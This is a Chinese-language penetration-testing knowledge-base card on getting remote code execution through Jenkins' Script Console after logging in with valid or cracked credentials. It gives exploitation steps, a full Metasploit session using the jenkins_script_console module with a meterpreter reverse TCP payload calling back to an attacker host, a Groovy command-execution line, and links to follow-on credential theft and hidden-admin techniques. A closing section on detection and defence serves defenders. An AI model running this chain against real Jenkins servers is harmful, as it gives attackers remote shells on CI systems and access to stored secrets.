---
id: web-java-component-jenkins-auth-script-console-rce
title: Jenkins 有效凭据登录后 Script Console Groovy 命令执行：msf jenkins_script_console 模块自动登录、取 Jenkins-Crumb 并投递反弹 Shell
type: scenario
domain: web
path: web/java/component
technique: jenkins-auth-script-console-groovy-rce
tags:
- jenkins
- java
- ci-cd
- script-console
- groovy
- rce
- credentials
- metasploit
- csrf-crumb
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1410
  verified_at: '2026-12-20T06:26:12+08:00'
  notes: 已对照原文全文与截图核对：msf jenkins_script_console 选项（RHOST/RPORT 8080/TARGETURI /、USERNAME/PASSWORD、payload、TARGET 1 Linux）及运行输出（Checking access to the script console、Logging in、Jenkins-Crumb、Sending Linux stager、Meterpreter session 1 opened）与原文截图一致；Jetty 9.4.z-SNAPSHOT 为环境信息；原文无受影响版本表述，未设 affected_versions；无人为杜撰（手动 Groovy 验证语句已标注为非原文截图）
url: /docs/web/java/component/web-java-component-jenkins-auth-script-console-rce/
draft: false
kb_aliases:
- Jenkins 登录后 Script Console RCE
- Jenkins 凭据登录命令执行
- jenkins_script_console 模块
- Jenkins 脚本命令行认证利用
- Jenkins-Crumb 利用
- Jenkins 弱口令 getshell
---

## 一句话结论

当 Jenkins 已开启登录认证、而攻击者拿到某个有效账号口令（弱口令、泄露哈希破解或跨服务复用）时，用该凭据登录后即可打开 Script Console（脚本命令行 `/script`），在其中执行任意 Groovy（如 `"cmd".execute()`）以 Jenkins 进程账号运行系统命令；Metasploit 自带模块 `exploit/multi/http/jenkins_script_console` 把「登录 → 取 Jenkins-Crumb → 校验 script console 权限 → 投递 Linux stager」一步完成，直接得到 meterpreter 会话。

## 原理

- **Script Console 是 Jenkins 的 Groovy 执行入口**：`/script`（管理页「脚本命令行」）接收任意 Groovy 脚本并在 Jenkins JVM 内运行，Groovy 的字符串 `.execute()` 等价于 `Runtime.exec`，因此能访问该页面就等于拥有 Jenkins 进程权限下的命令执行能力。它是设计功能而非漏洞，前提是能进入控制台。
- **已认证用户的权限默认很宽**：旧版 Jenkins 启用安全域后默认授予已认证用户很大的权限（“登录用户可做任何事”一类默认策略），普通登录用户往往也能打开 Manage Jenkins 下的 Script Console。本例目标存在登录页，需要先有凭据；用泄露页面破解出的账号口令登录 8080 面板后，MSF 模块即成功进入脚本控制台。
- **与未授权访问的区别**：未启用安全域的 Jenkins 匿名即可进 `/manage`，不需要凭据；本场景目标开启了登录认证，触发点是“有效凭据”，两者入口与载荷相同而触发条件不同。
- **登录与 CSRF**：Jenkins 登录后用会话 Cookie 保持身份；对 `/script` 的 POST 受 CSRF 保护，需要携带 `Jenkins-Crumb` 令牌。模块输出 `Using CSRF token: '...' (Jenkins-Crumb style)` 即说明它先在会话内获取了 crumb 再提交脚本。
- **MSF 模块流程**：`exploit/multi/http/jenkins_script_console` 用 USERNAME/PASSWORD 登录 → `Checking access to the script console` 确认 `/script` 可达 → 取得 crumb → 向 Script Console 提交 Groovy，由 Jenkins 主机下载并运行 Linux stager → 回连得到 meterpreter 会话。
- **权限边界**：命令以运行 Jenkins 的系统账号执行（通常不是 root）；后续还需要本地提权。模块 `TARGET` 按目标系统选择（本例 target 1 = Linux）。

## 触发条件

- Jenkins 面板（常见 8080 端口，本例为 Jetty 9.4.z-SNAPSHOT 提供 HTTP）对攻击者可达，且已开启登录认证（存在 `/login` 登录页）。
- 攻击者掌握一组有效 Jenkins 账号口令（弱口令、泄露哈希破解、口令复用等）。
- 该账号具备访问 Script Console（RUN_SCRIPTS/Admin/Manage）的权限：旧版 Jenkins 默认对已认证用户开放全部权限，此类实例常见；若管理员用细粒度授权策略收紧为仅管理员可用，则普通账号失败。
- Jenkins 主机能回连攻击者（或可换用其它载荷落地方式）时反弹型 payload 才成功。

## 利用步骤

1. 信息收集：`nmap -sV -p- <target>` 发现 8080 http（Jetty），浏览器访问确认是 Jenkins 登录页。
2. 获取有效凭据：使用泄露口令哈希的破解结果、弱口令或跨服务复用的账号口令，在登录页手工尝试确认可登录。
3. 手动确认（可选）：登录后访问 `http://<target>:8080/script`（Manage Jenkins → Script Console），在文本框提交 Groovy 验证命令执行，如 `println "id".execute().text`。
4. 工具化利用：启动 msfconsole，`use exploit/multi/http/jenkins_script_console`，依次设置 RHOSTS、RPORT、TARGETURI `/`、USERNAME、PASSWORD、`TARGET 1`（Linux）、payload 与 LHOST/LPORT。
5. 执行 `exploit`：模块输出 `Checking access to the script console`、`Logging in...`、`Using CSRF token: '...' (Jenkins-Crumb style)`、`Sending Linux stager...`，随后 `Meterpreter session opened`。
6. 进入会话后枚举主机（`/etc/crontab`、SUID、可写文件等）继续本地提权。

## PoC

```text
msf > use exploit/multi/http/jenkins_script_console
msf exploit(multi/http/jenkins_script_console) > set RHOSTS <target>
msf exploit(multi/http/jenkins_script_console) > set RPORT 8080
msf exploit(multi/http/jenkins_script_console) > set TARGETURI /
msf exploit(multi/http/jenkins_script_console) > set USERNAME <user>
msf exploit(multi/http/jenkins_script_console) > set PASSWORD <password>
msf exploit(multi/http/jenkins_script_console) > set TARGET 1          # Linux
msf exploit(multi/http/jenkins_script_console) > set payload linux/x86/meterpreter/reverse_tcp
msf exploit(multi/http/jenkins_script_console) > set LHOST <attacker>
msf exploit(multi/http/jenkins_script_console) > exploit

[*] Started reverse TCP handler on <attacker>:4444
[*] Checking access to the script console
[*] Logging in...
[*] Using CSRF token: '<token>' (Jenkins-Crumb style)
[*] <target>:8080 - Sending Linux stager...
[*] Sending stage (861480 bytes) to <target>
[*] Meterpreter session 1 opened (...
```

```groovy
// 手动验证（Script Console 通用最小语句，非原文截图）：命令在 Jenkins JVM 权限下执行
println "id".execute().text
```

## 变体与关联

- **未认证入口**：Jenkins 未启用安全域时无需凭据即可进 Script Console，见 [[web-java-component-jenkins-unauth-manage-script-console-rce]]；本卡与其的共同点是 `/script` Groovy 载荷，差异是触发条件（本卡需要有效凭据登录）。
- **凭据来源**：公开页面泄露无盐 MD5 哈希破解后跨端口复用见 [[pentest-initial-access-public-page-md5-hash-credential-reuse]]；任意文件读取拿 initialAdminPassword 登录见 [[pentest-initial-access-jenkins-initial-admin-password-file-read]]；Django DEBUG 泄露 Jenkins Basic 凭据见 [[web-python-framework-django-debug-settings-jenkins-basic-credential-leak]]。
- **进入 Script Console 后的进一步利用**：读 master.key/hudson.util.Secret 解密 credentials.xml 见 [[web-java-component-jenkins-script-console-master-key-credential-decrypt]]；向 agent 批量下发 Groovy 见 [[web-java-component-jenkins-remotingdiagnostics-agent-groovy-spray]]；创建隐藏管理员账号见 [[web-java-component-jenkins-hudson-private-security-realm-hidden-account]]。
- **变体**：账号口令有效但无 Script Console 权限时，可转向 Matrix Project 组合过滤器 Groovy 沙箱绕过（CVE-2019-1003031）等 Job 级入口，或 Jenkins CLI 文件读取（CVE-2024-23897）等其它路径。
- **边界**：账号无 RUN_SCRIPTS/管理员权限（启用细粒度授权）、`/script` 被反向代理封禁、开启 MFA 后口令登录失败、目标无法回连时，本链失败或需换载荷。

## 检测与防御

- **检测**：Web 访问日志中 `/login` POST 成功后在短时间内访问 `/script`、`/scriptText`、`/manage`；POST 体带 `Jenkins-Crumb` 且内容含 `.execute()`、`ProcessBuilder`、`Runtime`、`new URL(`、长 base64 串；Jenkins 进程（java）派生 shell/curl/wget 子进程或异常外连；同一来源先试其他端口再成功登录 Jenkins 的口令复用特征。
- **防御**：Jenkins 不暴露公网/限制来源 IP；强口令 + MFA；用 Role-based Authorization Strategy 只给必要账号 RUN_SCRIPTS/Admin 权限，普通用户不给 Manage；禁用或限制 Script Console；监控异常登录与脚本控制台访问。
- **应急**：重置可疑账号与 API token，排查 Script Console 执行记录、新增管理员与持久化 Job，清理 webshell/计划任务。
